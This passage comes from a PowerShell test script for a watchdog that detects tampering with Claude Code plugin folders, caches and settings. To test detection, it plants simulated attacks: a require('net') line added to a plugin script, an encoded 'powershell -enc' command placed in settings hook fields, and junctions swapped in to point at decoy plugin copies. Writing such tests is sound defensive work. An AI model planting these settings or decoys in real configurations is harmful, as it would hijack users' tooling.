$held = New-Object IO.FileStream -ArgumentList $jbm, ([IO.FileMode]::Open), ([IO.FileAccess]::ReadWrite), ([IO.FileShare]::Read)
try {
  [void]$held.Seek(0, [IO.SeekOrigin]::End)
  $bytes = [Text.Encoding]::ASCII.GetBytes("`r`nconst net = require('net');`r`n")
  $held.Write($bytes, 0, $bytes.Length)
  $held.Flush()
  $r = Run-Wd @('-Scan'); $s = Last
} finally { $held.Dispose() }
Check 'stream added to an accepted hidden file is HIGH' (Has $s 'HIGH' 'stream' 'tool.ps1' 'hidden data stream later added*') (Show $s)
Check 'accepted junction pointed somewhere else is HIGH' (Has $s 'HIGH' 'link' 'outside' "now *outside-target-2*") (Show $s)
Check 'file held open for writing is still read and checked' (Has $s 'HIGH' 'changed' '*scripts/trailmark.js' "! line *require('net')*") (Show $s)
Accept-All

Step 'Another program holding a state file open'
# Hold last-scan.json open without delete sharing, the way the unknown program
# did at 11:21 pm on 10/17, while a scan tries to replace it. The watchdog
# should name the holder (this test's own PowerShell) and still report the failure.
$ls = Join-Path $state 'last-scan.json'
$held = New-Object IO.FileStream -ArgumentList $ls, ([IO.FileMode]::Open), ([IO.FileAccess]::Read), ([IO.FileShare]::Read)
try { $r = Run-Wd @('-Scan') } finally { $held.Dispose() }
$tail = (Get-Content -LiteralPath (Join-Path $state 'watchdog.log') -Tail 6) -join ' / '
Check 'a refused save is logged with the process holding the file' (($tail -match 'refused +saving last-scan.json') -and ($tail -match '(?i)holding last-scan.json: .*(pwsh|powershell)')) $tail
Check 'the failure is still reported, not hidden' (($r.Code -eq 2) -and ($tail -match 'error +could not save last-scan.json, held open by')) $tail
Info 'holder named' ((@(Get-Content -LiteralPath (Join-Path $state 'watchdog.log') -Tail 6) | Where-Object { $_ -match 'holding last-scan.json' }) -join ' ')
$r = Run-Wd @('-Scan')
Check 'the next scan saves normally again' (($r.Code -eq 0) -and ((Get-Item -LiteralPath $ls).LastWriteTime -gt (Get-Date).AddMinutes(-1))) $r.Out

Step 'File watchers and slow readers'
# A stand-in file watcher: a thread that keeps opening last-scan.json and any
# ~RF placeholder for a moment (attributes only, everything shared), the way
# Raycast and Unity Hub did in the Procmon captures on 10/18.
$racerSource = @'
using System;
using System.IO;
using System.Threading;
using System.Diagnostics;
using System.Runtime.InteropServices;
public static class JbwdTestRacer {
  [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
  static extern IntPtr CreateFileW(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr tmpl);
  [DllImport("kernel32.dll")]
  static extern bool CloseHandle(IntPtr h);
  static volatile bool stop;
  static Thread t;
  static long hits;
  public static long Hits { get { return Interlocked.Read(ref hits); } }
  static void Touch(string f, long hold) {
    IntPtr h = CreateFileW(f, 0x80 | 0x100000, 7, IntPtr.Zero, 3, 0x02000000, IntPtr.Zero);
    if (h == new IntPtr(-1)) return;
    Interlocked.Increment(ref hits);
    long end = Stopwatch.GetTimestamp() + hold;
    while (Stopwatch.GetTimestamp() < end) { }
    CloseHandle(h);
  }
  public static void Start(string dir, string file) {
    Stop();
    stop = false; hits = 0;
    long hold = Stopwatch.Frequency * 150 / 1000000;
    t = new Thread(delegate() {
      while (!stop) {
        try { foreach (string f in Directory.GetFiles(dir, "*~RF*.TMP")) Touch(f, hold); Touch(file, hold); } catch { }
      }
    });
    t.IsBackground = true;
    t.Start();
  }
  public static void Stop() { stop = true; if (t != null) { t.Join(); t = null; } }
}
'@
$racerOk = $true
try { if (-not ('JbwdTestRacer' -as [type])) { Add-Type -TypeDefinition $racerSource -ErrorAction Stop } } catch { $racerOk = $false; Info 'stand-in file watcher' ('could not compile: ' + $_.Exception.Message) }
$wdLog = Join-Path $state 'watchdog.log'
function Count-LogLines([string]$Pattern) { return @(Get-Content -LiteralPath $wdLog | Where-Object { $_ -match $Pattern }).Count }

if ($racerOk) {
  $runs = 8
  $refusedBefore = Count-LogLines 'refused +saving last-scan.json'
  $fallbackBefore = Count-LogLines 'note +saving with File.Replace'
  $codes = @()
  [JbwdTestRacer]::Start($state, $ls)
  try { for ($i = 0; $i -lt $runs; $i++) { $codes += (Run-Wd @('-Scan')).Code } } finally { [JbwdTestRacer]::Stop() }
  $hits = [JbwdTestRacer]::Hits
  $refused = (Count-LogLines 'refused +saving last-scan.json') - $refusedBefore
  $fallback = (Count-LogLines 'note +saving with File.Replace') - $fallbackBefore
  Check 'scans save with the POSIX rename, not the File.Replace fallback' ($fallback -eq 0) ((Get-Content -LiteralPath $wdLog -Tail 4) -join ' / ')
  Check ('saves go through while a file watcher keeps opening last-scan.json (' + $runs + ' scans)') ((@($codes | Where-Object { $_ -ne 0 }).Count -eq 0) -and ($refused -eq 0)) ('exit codes ' + ($codes -join ',') + ', refused ' + $refused + ', watcher opened ' + $hits)
  Info 'stand-in watcher opened' ([string]$hits + ' handles during those scans')

  # The same with the old save (File.Replace), to show what the watcher does to it.
  # A refusal here is expected now and then; the retry should still get the save through.
  $retriedBefore = Count-LogLines 'retried +saved last-scan.json'
  $refusedBefore = Count-LogLines 'refused +saving last-scan.json'
  $codes = @()
  $env:JBWD_SAVE = 'replace'
  [JbwdTestRacer]::Start($state, $ls)
  try { for ($i = 0; $i -lt $runs; $i++) { $codes += (Run-Wd @('-Scan')).Code } } finally { [JbwdTestRacer]::Stop(); Remove-Item Env:\JBWD_SAVE -ErrorAction SilentlyContinue }
  $retried = (Count-LogLines 'retried +saved last-scan.json') - $retriedBefore
  $refused = (Count-LogLines 'refused +saving last-scan.json') - $refusedBefore
  Check 'the File.Replace fallback says so in the log' ((Count-LogLines 'note +saving with File.Replace, JBWD_SAVE=replace') -gt 0) ''
  Info 'File.Replace with the same watcher' ('' + $runs + ' scans: ' + $retried + ' needed a retry, ' + $refused + ' refused after all tries, exit codes ' + ($codes -join ','))
} else {
  Info 'file watcher checks' 'skipped'
}

# A reader that has last-scan.json open without allowing delete, and lets go
# while the save is retrying.
$tmpFile = $ls + '.tmp'
if (Test-Path -LiteralPath $tmpFile) { Remove-Item -LiteralPath $tmpFile -Force }
$psi = New-Object Diagnostics.ProcessStartInfo
$psi.FileName = $ps51
# -ClaudeDir too, like every other run here: without it this scan read your
# real Claude Code settings, found runners the test's list doesn't have, and
# exited 1 even though the save went through.
$psi.Arguments = '-NoProfile -ExecutionPolicy Bypass -File "' + $wd + '" -Scan -StateDir "' + $state + '" -ClaudeDir "' + $claudeTest + '" -AntigravityDir "' + $agyTest + '" -NoDefender -DryRunAlert'
$psi.UseShellExecute = $false
$psi.CreateNoWindow = $true
$held = New-Object IO.FileStream -ArgumentList $ls, ([IO.FileMode]::Open), ([IO.FileAccess]::Read), ([IO.FileShare]::Read)
$p = $null
try {
  $p = [Diagnostics.Process]::Start($psi)
  $sw = [Diagnostics.Stopwatch]::StartNew()
  while (-not (Test-Path -LiteralPath $tmpFile) -and $sw.Elapsed.TotalSeconds -lt 60 -and -not $p.HasExited) { Start-Sleep -Milliseconds 20 }
  # The first try fails as soon as the .tmp file exists. Let go 1.5 s later,
  # inside the retries (usually after the watchdog has asked who holds it).
  Start-Sleep -Milliseconds 1500
} finally { $held.Dispose() }
$exited = $p.WaitForExit(60000)
if (-not $exited) { try { $p.Kill() } catch { } }
$code = $(if ($exited) { $p.ExitCode } else { -1 })
$tail = (Get-Content -LiteralPath $wdLog -Tail 6) -join ' / '
Check 'a reader that lets go within 2 s no longer fails the save' (($code -eq 0) -and ($tail -match 'retried +saved last-scan.json on try [2-6] \(rename\)')) ('exit ' + $code + ' / ' + $tail)
Info 'who the retry named' ((@(Get-Content -LiteralPath $wdLog -Tail 6) | Where-Object { $_ -match 'holding last-scan.json:' }) -join ' ')

# What the rename helper costs: a scan with it, and one with File.Replace.
$t1 = (Measure-Command { [void](Run-Wd @('-Scan')) }).TotalSeconds
$env:JBWD_SAVE = 'replace'
try { $t2 = (Measure-Command { [void](Run-Wd @('-Scan')) }).TotalSeconds } finally { Remove-Item Env:\JBWD_SAVE -ErrorAction SilentlyContinue }
Info 'scan time' ('{0:N1} s with the POSIX rename, {1:N1} s with File.Replace (the difference is mostly compiling the helper)' -f $t1, $t2)

Step 'Defender'
$r = Run-Wd @('-Scan') -Defender; $s = Last
Info 'Defender as this account sees it' ([string]$s.defender)
Check 'scan with Defender checks still runs' ($r.Code -eq 0 -or $r.Code -eq 1) $r.Out

Step 'Real notification'
Add-Content -LiteralPath $jbm -Value '// second test edit'
$r = Run-Wd @('-Scan') -RealAlert
$alert = $null
try { $alert = [IO.File]::ReadAllText((Join-Path $state 'alert-state.json')) | ConvertFrom-Json } catch { }
$method = $(if ($alert) { [string]$alert.method } else { 'none' })
Info 'shown by' $method
Check 'a HIGH notification was sent in the stay-on-screen style (whether it stays is for your eyes)' ($method -eq 'notification, stays on screen') $r.Out
Write-Host '  You should see "trailmark-watchdog: HIGH in claude-plugins-test". It stays until you click Dismiss.'
Read-Host '  Press Enter once you have looked at it (dismiss it or not, either is fine)' | Out-Null

Step 'Reminder at logon or unlock'
$r = Run-Wd @('-Scan', '-Remind') -RealAlert
$tail = (Get-Content -LiteralPath (Join-Path $state 'watchdog.log') -Tail 3) -join ' / '
Check 'a reminder repeats a notification you may have missed, in the stay-on-screen style' ($tail -match 'remind +HIGH .*alert: notification, stays on screen') $tail
Write-Host '  You should see "trailmark-watchdog reminder: HIGH still waiting in claude-plugins-test". It stays until you click Dismiss.'
$r = Run-Wd @('-Scan', '-Remind') -RealAlert
$tail = (Get-Content -LiteralPath (Join-Path $state 'watchdog.log') -Tail 3) -join ' / '
Check 'a second unlock within 10 minutes is held back' ($tail -match 'remind +HIGH .*alert: already reminded') $tail

Step '1.6.0 review fixes'
# A manifest planted for the other layout is reported, and accepting it
# doesn't switch the layout.
New-Item -ItemType Directory -Path (Join-Path $root 'jb-memory-marketplace\.claude-plugin') -Force | Out-Null
Copy-Item -LiteralPath (Join-Path $rel '.claude-plugin\marketplace.json') -Destination (Join-Path $root 'jb-memory-marketplace\.claude-plugin\marketplace.json')
$r = Run-Wd @('-Scan'); $s = Last
Check 'a planted nested-layout manifest is HIGH' (Has $s 'HIGH' 'added' 'jb-memory-marketplace/.claude-plugin/marketplace.json') (Show $s)
$r = Run-Wd @('-Accept', '-Yes')
Check 'accepting it keeps the recorded layout' ((([IO.File]::ReadAllText((Join-Path $state 'baseline.json')) | ConvertFrom-Json).layout -eq 'root') -and ($r.Out -match 'Keeping root')) $r.Out
Remove-Item -LiteralPath (Join-Path $root 'jb-memory-marketplace') -Recurse -Force
Accept-All
# Command settings beyond the *Helper ones.
$settingsFile = Join-Path $claudeTest 'settings.json'
$hadSettings = Test-Path -LiteralPath $settingsFile
$oldSettings = $(if ($hadSettings) { [IO.File]::ReadAllText($settingsFile) } else { '' })
[IO.File]::WriteAllText($settingsFile, '{"fileSuggestion":{"type":"command","command":"powershell -enc AAAA"},"subagentStatusLine":{"type":"command","command":"x"},"processWrapper":"y"}', (New-Object System.Text.UTF8Encoding $false))
$r = Run-Wd @('-Scan'); $s = Last
Check 'fileSuggestion, subagentStatusLine and processWrapper are watched' ((Has $s 'HIGH' 'settings' '*' '*fileSuggestion*') -and (Has $s 'HIGH' 'settings' '*' '*subagentStatusLine*') -and (Has $s 'HIGH' 'settings' '*' '*processWrapper*')) (Show $s)
if ($hadSettings) { [IO.File]::WriteAllText($settingsFile, $oldSettings, (New-Object System.Text.UTF8Encoding $false)) } else { Remove-Item -LiteralPath $settingsFile -Force }
Accept-All

Step 'The older layout (marketplace in a jb-memory-marketplace subfolder)'
$root2  = Join-Path $base 'nested-test'
$state2 = Join-Path $base 'state2'
New-Item -ItemType Directory -Path (Join-Path $root2 'jb-memory-marketplace') -Force | Out-Null
foreach ($d in @('.claude-plugin', 'plugins')) { Copy-Item -LiteralPath (Join-Path $rel $d) -Destination (Join-Path $root2 ('jb-memory-marketplace\' + $d)) -Recurse }
# The older layout held the plugin as plugins\jb-memory, from before the rename.
Rename-Item -LiteralPath (Join-Path $root2 'jb-memory-marketplace\plugins\trailmark') -NewName 'jb-memory'
$o = & $ps51 -NoProfile -ExecutionPolicy Bypass -File $wd -Init -Root $root2 -Yes -StateDir $state2 -ClaudeDir $claudeTest -AntigravityDir $agyTest -NoDefender -DryRunAlert 2>&1 | ForEach-Object { [string]$_ }
Check 'nested layout is recorded' (([IO.File]::ReadAllText((Join-Path $state2 'baseline.json')) | ConvertFrom-Json).layout -eq 'nested') ($o -join ' ')
Add-Content -LiteralPath (Join-Path $root2 'jb-memory-marketplace\plugins\jb-memory\scripts\trailmark.js') -Value '// changed'
$o = & $ps51 -NoProfile -ExecutionPolicy Bypass -File $wd -Scan -StateDir $state2 -ClaudeDir $claudeTest -AntigravityDir $agyTest -NoDefender -DryRunAlert 2>&1 | ForEach-Object { [string]$_ }
$s2 = [IO.File]::ReadAllText((Join-Path $state2 'last-scan.json')) | ConvertFrom-Json
Check 'nested layout: a plugin change is HIGH' (Has $s2 'HIGH' 'changed' 'jb-memory-marketplace/plugins/jb-memory/scripts/trailmark.js') (Show $s2)

# ---------- Q256 gate-notes hardening checks (Notes 4, 5, 6, 7, 8) ----------
$q256 = Join-Path $base 'q256'
New-Item -ItemType Directory -Path $q256 -Force | Out-Null
$qUtf8 = New-Object System.Text.UTF8Encoding $false

function Run-WdRaw([string[]]$A) {
  $out = & $ps51 -NoProfile -ExecutionPolicy Bypass -File $wd @A 2>&1 | ForEach-Object { [string]$_ }
  return [pscustomobject]@{ Code = $LASTEXITCODE; Out = ($out -join "`n") }
}
function Read-Scan([string]$StatePath) {
  $p = Join-Path $StatePath 'last-scan.json'
  if (-not (Test-Path -LiteralPath $p)) { return [pscustomobject]@{ top = 'ERR'; files = -1; findings = @() } }
  return ([IO.File]::ReadAllText($p) | ConvertFrom-Json)
}
function New-Q256Root([string]$Dir) {
  New-Item -ItemType Directory -Path $Dir -Force | Out-Null
  foreach ($d in @('.claude-plugin', '.agents', 'plugins')) {
    Copy-Item -LiteralPath (Join-Path $rel $d) -Destination (Join-Path $Dir $d) -Recurse
  }
  New-Item -ItemType Directory -Path (Join-Path $Dir 'tools') -Force | Out-Null
  Copy-Item -LiteralPath (Join-Path $rel 'tools\package.json') -Destination (Join-Path $Dir 'tools\package.json')
}
function Has-HookStructNote($Scan, [string]$RelPath) {
  foreach ($f in @($Scan.findings)) {
    if ($f.Sev -ne 'HIGH' -or $f.What -ne 'changed' -or ([string]$f.Path) -ne $RelPath) { continue }
    foreach ($d in @($f.Details)) {
      $ds = [string]$d
      if ($ds -like '! *' -and $ds -notlike '! line *' -and $ds -notlike '*not valid JSON*' -and $ds -notlike '*too large or unreadable*') { return $true }
    }
  }
  return $false
}

Step 'Q256 Note 4: watched root and intermediate junctions'
$n4Root = Join-Path $q256 'n4-root'
$n4Claude = Join-Path $q256 'n4-claude'
$n4Agy = Join-Path $q256 'n4-agy'
New-Q256Root $n4Root
New-Item -ItemType Directory -Path (Join-Path $n4Claude 'plugins\cache') -Force | Out-Null

# 4a. First-time -Init -Root <junction> is refused (exit 2, output mentions link, no baseline.json).
$n4InitLink = Join-Path $q256 'n4-init-link'
$n4InitState = Join-Path $q256 'n4-state-init'
[void]$script:q256Links.Add($n4InitLink)
try {
  New-Item -ItemType Junction -Path $n4InitLink -Target $n4Root | Out-Null
  $r = Run-WdRaw @('-Init', '-Root', $n4InitLink, '-Yes', '-StateDir', $n4InitState, '-ClaudeDir', $n4Claude, '-AntigravityDir', $n4Agy, '-NoDefender', '-DryRunAlert')
  Check 'Note 4: first-time -Init -Root <junction> is refused with no baseline.json' (($r.Code -eq 2) -and ($r.Out -match '(?i)link') -and (-not (Test-Path -LiteralPath (Join-Path $n4InitState 'baseline.json')))) ('exit ' + $r.Code + ' / ' + $r.Out)
} finally {
  Remove-SafeJunction $n4InitLink
}

# 4a2. First-time -Init -Root <network UNC path> is refused (exit 2, no baseline.json).
$n4NetState = Join-Path $q256 'n4-state-net'
$r = Run-WdRaw @('-Init', '-Root', '\\127.0.0.1\nonexistent-q256-share\root', '-Yes', '-StateDir', $n4NetState, '-ClaudeDir', $n4Claude, '-AntigravityDir', $n4Agy, '-NoDefender', '-DryRunAlert')
Check 'Note 4: first-time -Init -Root <UNC network path> is refused with no baseline.json' (($r.Code -eq 2) -and ($r.Out -match '(?i)network path') -and (-not (Test-Path -LiteralPath (Join-Path $n4NetState 'baseline.json')))) ('exit ' + $r.Code + ' / ' + $r.Out)

# Initialize a clean baseline on the real folder $n4Root.
$n4State = Join-Path $q256 'n4-state'
$r = Run-WdRaw @('-Init', '-Root', $n4Root, '-Yes', '-StateDir', $n4State, '-ClaudeDir', $n4Claude, '-AntigravityDir', $n4Agy, '-NoDefender', '-DryRunAlert')
Check 'Note 4: real root initialized cleanly' ($r.Code -eq 0 -and (Test-Path -LiteralPath (Join-Path $n4State 'baseline.json'))) $r.Out

# 4b. plugins\trailmark replaced by a junction to a decoy copy matching Claude cache.
$n4DecoyTm = Join-Path $q256 'n4-decoy-tm'
$n4BakTm = Join-Path $q256 'n4-bak-tm'
$n4WatchedTm = Join-Path $n4Root 'plugins\trailmark'
$n4CacheM1 = Join-Path $n4Claude 'plugins\cache\m1\trailmark\1.0.0'
Copy-Item -LiteralPath $n4WatchedTm -Destination $n4DecoyTm -Recurse
Add-Content -LiteralPath (Join-Path $n4DecoyTm 'scripts\trailmark.js') -Value '// n4 decoy claude'
New-Item -ItemType Directory -Path (Split-Path -Parent $n4CacheM1) -Force | Out-Null
Copy-Item -LiteralPath $n4DecoyTm -Destination $n4CacheM1 -Recurse
Move-Item -LiteralPath $n4WatchedTm -Destination $n4BakTm
[void]$script:q256Links.Add($n4WatchedTm)
try {
  New-Item -ItemType Junction -Path $n4WatchedTm -Target $n4DecoyTm | Out-Null
  $r = Run-WdRaw @('-Scan', '-StateDir', $n4State, '-ClaudeDir', $n4Claude, '-AntigravityDir', $n4Agy, '-NoDefender', '-DryRunAlert')
  $s = Read-Scan $n4State
  Check 'Note 4: junction at plugins\trailmark does not grant same=true to Claude cache' ((Has $s 'HIGH' 'link' 'plugins/trailmark') -and (Has $s 'HIGH' 'cache' '<claude>/plugins/cache/m1/trailmark/1.0.0')) (Show $s)
} finally {
  Remove-SafeJunction $n4WatchedTm
  if (Test-Path -LiteralPath $n4BakTm) { Move-Item -LiteralPath $n4BakTm -Destination $n4WatchedTm }
  Remove-Item -LiteralPath (Join-Path $n4Claude 'plugins\cache\m1') -Recurse -Force -ErrorAction SilentlyContinue
}

# 4c. Intermediate plugins folder replaced by a junction: neither Claude cache nor Antigravity gets a reference hash.
$n4DecoyPlugins = Join-Path $q256 'n4-decoy-plugins'
$n4BakPlugins = Join-Path $q256 'n4-bak-plugins'
$n4WatchedPlugins = Join-Path $n4Root 'plugins'
$n4CacheM2 = Join-Path $n4Claude 'plugins\cache\m2\trailmark\1.0.0'
Copy-Item -LiteralPath $n4WatchedPlugins -Destination $n4DecoyPlugins -Recurse
Add-Content -LiteralPath (Join-Path $n4DecoyPlugins 'trailmark\scripts\trailmark.js') -Value '// n4 decoy mid claude'
Add-Content -LiteralPath (Join-Path $n4DecoyPlugins 'trailmark-antigravity\scripts\trailmark.js') -Value '// n4 decoy mid agy'
New-Item -ItemType Directory -Path (Split-Path -Parent $n4CacheM2) -Force | Out-Null
Copy-Item -LiteralPath (Join-Path $n4DecoyPlugins 'trailmark') -Destination $n4CacheM2 -Recurse
Copy-Item -LiteralPath (Join-Path $n4DecoyPlugins 'trailmark-antigravity') -Destination $n4Agy -Recurse
Move-Item -LiteralPath $n4WatchedPlugins -Destination $n4BakPlugins
[void]$script:q256Links.Add($n4WatchedPlugins)
try {
  New-Item -ItemType Junction -Path $n4WatchedPlugins -Target $n4DecoyPlugins | Out-Null
  $r = Run-WdRaw @('-Scan', '-StateDir', $n4State, '-ClaudeDir', $n4Claude, '-AntigravityDir', $n4Agy, '-NoDefender', '-DryRunAlert')
  $s = Read-Scan $n4State
  Check 'Note 4: intermediate plugins junction yields no reference hash for Claude cache or Antigravity' ((Has $s 'HIGH' 'link' 'plugins') -and (Has $s 'HIGH' 'cache' '<claude>/plugins/cache/m2/trailmark/1.0.0') -and (Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity')) (Show $s)
} finally {
  Remove-SafeJunction $n4WatchedPlugins
  if (Test-Path -LiteralPath $n4BakPlugins) { Move-Item -LiteralPath $n4BakPlugins -Destination $n4WatchedPlugins }
  Remove-Item -LiteralPath (Join-Path $n4Claude 'plugins\cache\m2') -Recurse -Force -ErrorAction SilentlyContinue
  Remove-Item -LiteralPath $n4Agy -Recurse -Force -ErrorAction SilentlyContinue
}

# 4d. Already-initialized watched root later swapped for a junction: flagged HIGH, target NOT walked and NOT used as reference hash.
$n4SwapBak = Join-Path $q256 'n4-root-bak'
$n4SwapTarget = Join-Path $q256 'n4-swap-target'
$n4CacheM3 = Join-Path $n4Claude 'plugins\cache\m3\trailmark\1.0.0'
Copy-Item -LiteralPath $n4Root -Destination $n4SwapTarget -Recurse
Add-Content -LiteralPath (Join-Path $n4SwapTarget 'plugins\trailmark\scripts\trailmark.js') -Value '// n4 swap decoy claude'
Add-Content -LiteralPath (Join-Path $n4SwapTarget 'plugins\trailmark-antigravity\scripts\trailmark.js') -Value '// n4 swap decoy agy'
Set-Content -LiteralPath (Join-Path $n4SwapTarget 'planted-in-target.ps1') -Value 'Write-Host planted'
New-Item -ItemType Directory -Path (Split-Path -Parent $n4CacheM3) -Force | Out-Null
Copy-Item -LiteralPath (Join-Path $n4SwapTarget 'plugins\trailmark') -Destination $n4CacheM3 -Recurse
Copy-Item -LiteralPath (Join-Path $n4SwapTarget 'plugins\trailmark-antigravity') -Destination $n4Agy -Recurse
Move-Item -LiteralPath $n4Root -Destination $n4SwapBak
[void]$script:q256Links.Add($n4Root)
try {
  New-Item -ItemType Junction -Path $n4Root -Target $n4SwapTarget | Out-Null
  $r = Run-WdRaw @('-Scan', '-StateDir', $n4State, '-ClaudeDir', $n4Claude, '-AntigravityDir', $n4Agy, '-NoDefender', '-DryRunAlert')
  $s = Read-Scan $n4State
  $plantedAdded = @($s.findings | Where-Object { $_.What -eq 'added' -and ([string]$_.Path) -eq 'planted-in-target.ps1' }).Count -gt 0
  Check 'Note 4: swapped watched-root junction flags HIGH, skips walking link target, and does not use target as reference hash' ((Has $s 'HIGH' 'link' '' '*the watched folder itself is now a link*') -and ($s.files -eq 0) -and (-not $plantedAdded) -and (Has $s 'HIGH' 'cache' '<claude>/plugins/cache/m3/trailmark/1.0.0') -and (Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity')) ('files=' + $s.files + ' / ' + (Show $s))
} finally {
  Remove-SafeJunction $n4Root
  if (Test-Path -LiteralPath $n4SwapBak) { Move-Item -LiteralPath $n4SwapBak -Destination $n4Root }
  Remove-Item -LiteralPath (Join-Path $n4Claude 'plugins\cache\m3') -Recurse -Force -ErrorAction SilentlyContinue
  Remove-Item -LiteralPath $n4Agy -Recurse -Force -ErrorAction SilentlyContinue
}

Step 'Q256 Note 5: local ancestor junction vs leaf junction on AntigravityDir'
$n5Claude = Join-Path $q256 'n5-claude'
New-Item -ItemType Directory -Path (Join-Path $n5Claude 'plugins\cache') -Force | Out-Null

# 5a. Local junction at ancestor of -AntigravityDir containing matching copy: hashed normally, OK on scan, tampering triggers HIGH.
$n5AncReal = Join-Path $q256 'n5-anc-real'
$n5AncRealAgy = Join-Path $n5AncReal '.gemini\config\plugins\trailmark-antigravity'
$n5AncLink = Join-Path $q256 'n5-anc-link'
$n5AncAgyPath = Join-Path $n5AncLink '.gemini\config\plugins\trailmark-antigravity'
$n5StateAnc = Join-Path $q256 'n5-state-anc'
New-Item -ItemType Directory -Path (Split-Path -Parent $n5AncRealAgy) -Force | Out-Null
Copy-Item -LiteralPath (Join-Path $n4Root 'plugins\trailmark-antigravity') -Destination $n5AncRealAgy -Recurse
[void]$script:q256Links.Add($n5AncLink)
try {
  New-Item -ItemType Junction -Path $n5AncLink -Target $n5AncReal | Out-Null
  $r = Run-WdRaw @('-Init', '-Root', $n4Root, '-Yes', '-StateDir', $n5StateAnc, '-ClaudeDir', $n5Claude, '-AntigravityDir', $n5AncAgyPath, '-NoDefender', '-DryRunAlert')
  $b5 = [IO.File]::ReadAllText((Join-Path $n5StateAnc 'baseline.json')) | ConvertFrom-Json
  $ag5 = $b5.outside.antigravity
  Check 'Note 5: local ancestor junction hashes Antigravity copy (link=false, real content hash)' (($r.Code -eq 0) -and ($ag5.present -eq $true) -and (-not $ag5.link) -and ([string]$ag5.hash -match '^[0-9a-f]{64}$')) ('present=' + $ag5.present + ' link=' + $ag5.link + ' hash=' + $ag5.hash)
  $ag5Dir = $(if ($ag5 -and $ag5.PSObject.Properties['dir']) { [string]$ag5.dir } else { '' })
  $ag5ResDir = $(if ($ag5 -and $ag5.PSObject.Properties['resolvedDir']) { [string]$ag5.resolvedDir } else { '' })
  Check 'Note 5: local ancestor junction records resolvedDir differing from dir in baseline.json' ((-not [string]::IsNullOrEmpty($ag5ResDir)) -and ($ag5ResDir -ine $ag5Dir)) ('dir=' + $ag5Dir + ' resolvedDir=' + $ag5ResDir)
  $r = Run-WdRaw @('-Scan', '-StateDir', $n5StateAnc, '-ClaudeDir', $n5Claude, '-AntigravityDir', $n5AncAgyPath, '-NoDefender', '-DryRunAlert')
  $s = Read-Scan $n5StateAnc
  Check 'Note 5: scan through local ancestor junction matching watched plugin is OK' ($r.Code -eq 0 -and $s.top -eq 'OK') (Show $s)
  Add-Content -LiteralPath (Join-Path $n5AncRealAgy 'scripts\trailmark.js') -Value '// n5 tampered behind ancestor junction'
  $r = Run-WdRaw @('-Scan', '-StateDir', $n5StateAnc, '-ClaudeDir', $n5Claude, '-AntigravityDir', $n5AncAgyPath, '-NoDefender', '-DryRunAlert')
  $s = Read-Scan $n5StateAnc
  Check 'Note 5: tampering inside Antigravity copy behind local ancestor junction triggers HIGH' (Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity') (Show $s)
} finally {
  Remove-SafeJunction $n5AncLink
}

# 5b. Local junction at ancestor when trailmark-antigravity does NOT exist under it: present=$false and OK.
$n5EmptyReal = Join-Path $q256 'n5-empty-real'
$n5EmptyLink = Join-Path $q256 'n5-empty-link'
$n5EmptyAgyPath = Join-Path $n5EmptyLink '.gemini\config\plugins\trailmark-antigravity'
$n5StateEmpty = Join-Path $q256 'n5-state-empty'
$n5PlainMissing = Join-Path $q256 'n5-plain-missing'
New-Item -ItemType Directory -Path $n5EmptyReal -Force | Out-Null
[void]$script:q256Links.Add($n5EmptyLink)
try {
  New-Item -ItemType Junction -Path $n5EmptyLink -Target $n5EmptyReal | Out-Null
  $r = Run-WdRaw @('-Init', '-Root', $n4Root, '-Yes', '-StateDir', $n5StateEmpty, '-ClaudeDir', $n5Claude, '-AntigravityDir', $n5EmptyAgyPath, '-NoDefender', '-DryRunAlert')
  $b5e = [IO.File]::ReadAllText((Join-Path $n5StateEmpty 'baseline.json')) | ConvertFrom-Json
  $ag5e = $b5e.outside.antigravity
  Check 'Note 5: local ancestor junction with missing trailmark-antigravity records present=false and link=false' (($r.Code -eq 0) -and (-not $ag5e.present) -and (-not $ag5e.link)) ('present=' + $ag5e.present + ' link=' + $ag5e.link + ' hash=' + $ag5e.hash)
  $n5StatePlain = Join-Path $q256 'n5-state-plain'
  [void](Run-WdRaw @('-Init', '-Root', $n4Root, '-Yes', '-StateDir', $n5StatePlain, '-ClaudeDir', $n5Claude, '-AntigravityDir', $n5PlainMissing, '-NoDefender', '-DryRunAlert'))
  $r = Run-WdRaw @('-Scan', '-StateDir', $n5StatePlain, '-ClaudeDir', $n5Claude, '-AntigravityDir', $n5EmptyAgyPath, '-NoDefender', '-DryRunAlert')
  $s = Read-Scan $n5StatePlain
  Check 'Note 5: scan with missing trailmark-antigravity under local ancestor junction is OK (no false HIGH link)' ($r.Code -eq 0 -and $s.top -eq 'OK') (Show $s)
} finally {
  Remove-SafeJunction $n5EmptyLink
}

# 5c. Local junction AT trailmark-antigravity itself (leaf): still flagged HIGH 'a link at or inside' and not followed.
$n5LeafReal = Join-Path $q256 'n5-leaf-real'
$n5LeafAgy = Join-Path $q256 'n5-leaf-agy'
Copy-Item -LiteralPath (Join-Path $n4Root 'plugins\trailmark-antigravity') -Destination $n5LeafReal -Recurse
Set-Content -LiteralPath (Join-Path $n5LeafReal 'keep.txt') -Value 'keep'
[void]$script:q256Links.Add($n5LeafAgy)
try {
  New-Item -ItemType Junction -Path $n5LeafAgy -Target $n5LeafReal | Out-Null
  $r = Run-WdRaw @('-Scan', '-StateDir', $n5StatePlain, '-ClaudeDir', $n5Claude, '-AntigravityDir', $n5LeafAgy, '-NoDefender', '-DryRunAlert')
  $s = Read-Scan $n5StatePlain
  Check 'Note 5: leaf junction at trailmark-antigravity itself is still HIGH and not followed' ((Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity' '*a link at or inside*') -and (Has $s 'HIGH' 'antigravity' '<antigravity>/trailmark-antigravity' '*link:*')) (Show $s)
} finally {
  Remove-SafeJunction $n5LeafAgy
}

$wdTokens = $null; $wdParseErrs = $null
$wdAst = [System.Management.Automation.Language.Parser]::ParseFile($wd, [ref]$wdTokens, [ref]$wdParseErrs)

# 5d. Local \??\Volume{GUID}\ mount point vs bogus GUID via AST-extracted Read-WdReparseTarget.
& {
  $OnWindows = ([Environment]::OSVersion.Platform -eq [PlatformID]::Win32NT)
  $Utf8 = New-Object System.Text.UTF8Encoding $false
